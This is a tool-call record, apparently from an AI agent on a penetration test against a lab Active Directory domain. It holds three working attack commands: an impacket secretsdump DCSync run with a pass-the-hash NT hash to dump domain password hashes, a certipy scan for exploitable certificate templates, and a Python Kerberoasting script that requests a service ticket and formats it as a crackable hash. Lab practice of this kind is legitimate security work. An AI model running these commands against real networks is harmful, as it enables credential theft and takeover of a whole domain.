# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"secretsdump_dcsync_11","params":{"accepted-exit-codes":"0,1","command":"python3 -c \"import impacket.examples.secretsdump as m; print('module ok')\" 2\u003e\u00261 | tail -2; echo '--- run ---'; timeout 240 python3 -m impacket.examples.secretsdump 'NORTH/robb.stark@192.168.56.11' -hashes :831486ac7f26860c9e2f51ac91e1a07a -just-dc-ntlm -use-vss 2\u003e\u00261 | grep -viE 'warn|OpenSSL|cryptography' | head -40","timeout":300},"reason":"以 robb.stark 哈希对 .11 DC 执行 secretsdump（DCSync/VSS）导出域哈希","tool_name":"bash"},{"identifier":"certipy_find_adcs","params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 timeout 180 certipy find -u 'robb.stark@north.sevenkingdoms.local' -hashes ':831486ac7f26860c9e2f51ac91e1a07a' -dc-ip 192.168.56.11 -stdout 2\u003e\u00261 | grep -viE 'OpenSSL|cryptography|warn' | head -60","timeout":240},"reason":"certipy 枚举 north 域 ADCS CA/模板与 ESC 配置","tool_name":"bash"},{"identifier":"kerberoast_type_debug","params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nfrom binascii import unhexlify\nfrom impacket.krb5.kerberosv5 import getKerberosTGT, getKerberosTGS\nfrom impacket.krb5.types import Principal\nDOMAIN=\"NORTH.SEVENKINGDOMS.LOCAL\"; KDC=\"192.168.56.11\"; NT=\"831486ac7f26860c9e2f51ac91e1a07a\"\ncn=Principal(\"robb.stark\", type=1); sn=Principal(\"krbtgt/%s\"%DOMAIN, type=2)\ntgt, cipher, oldKey, sessionKey = getKerberosTGT(cn, \"\", DOMAIN, b\"\", unhexlify(NT), b\"\", KDC, requestPAC=False, serverName=sn)\nprint(\"types: tgt=%s cipher=%s oldKey=%s sessionKey=%s\" % (type(tgt), type(cipher), type(oldKey), type(sessionKey)), flush=True)\nspn=\"MSSQLSvc/castelblack.north.sevenkingdoms.local:1433\"\nsname=Principal(spn, type=2)\nfor label,args in [(\"cipher+sessionKey\",(tgt,cipher,sessionKey)),(\"cipher.contents+sessionKey.contents\",(tgt,getattr(cipher,'contents',cipher),getattr(sessionKey,'contents',sessionKey)))]:\n    try:\n        tgs, tcipher, oldSess, sess = getKerberosTGS(sname, DOMAIN, KDC, *args)\n        raw=bytes(tcipher)\n        print(\"OK\",label,\"$krb5tgs$23$*sql_svc$%s$%s*$%s$%s\" % (DOMAIN, spn, raw[:16].hex(), raw[16:].hex()), flush=True)\n        break\n    except Exception as e:\n        print(\"FAIL\",label,type(e).__name__,str(e)[:100], flush=True)\nPY","timeout":180},"reason":"调试 getKerberosTGS 参数类型以完成 Kerberoast","tool_name":"bash"}],"identifier":"dcsync_certipy_kerberoast"}
```

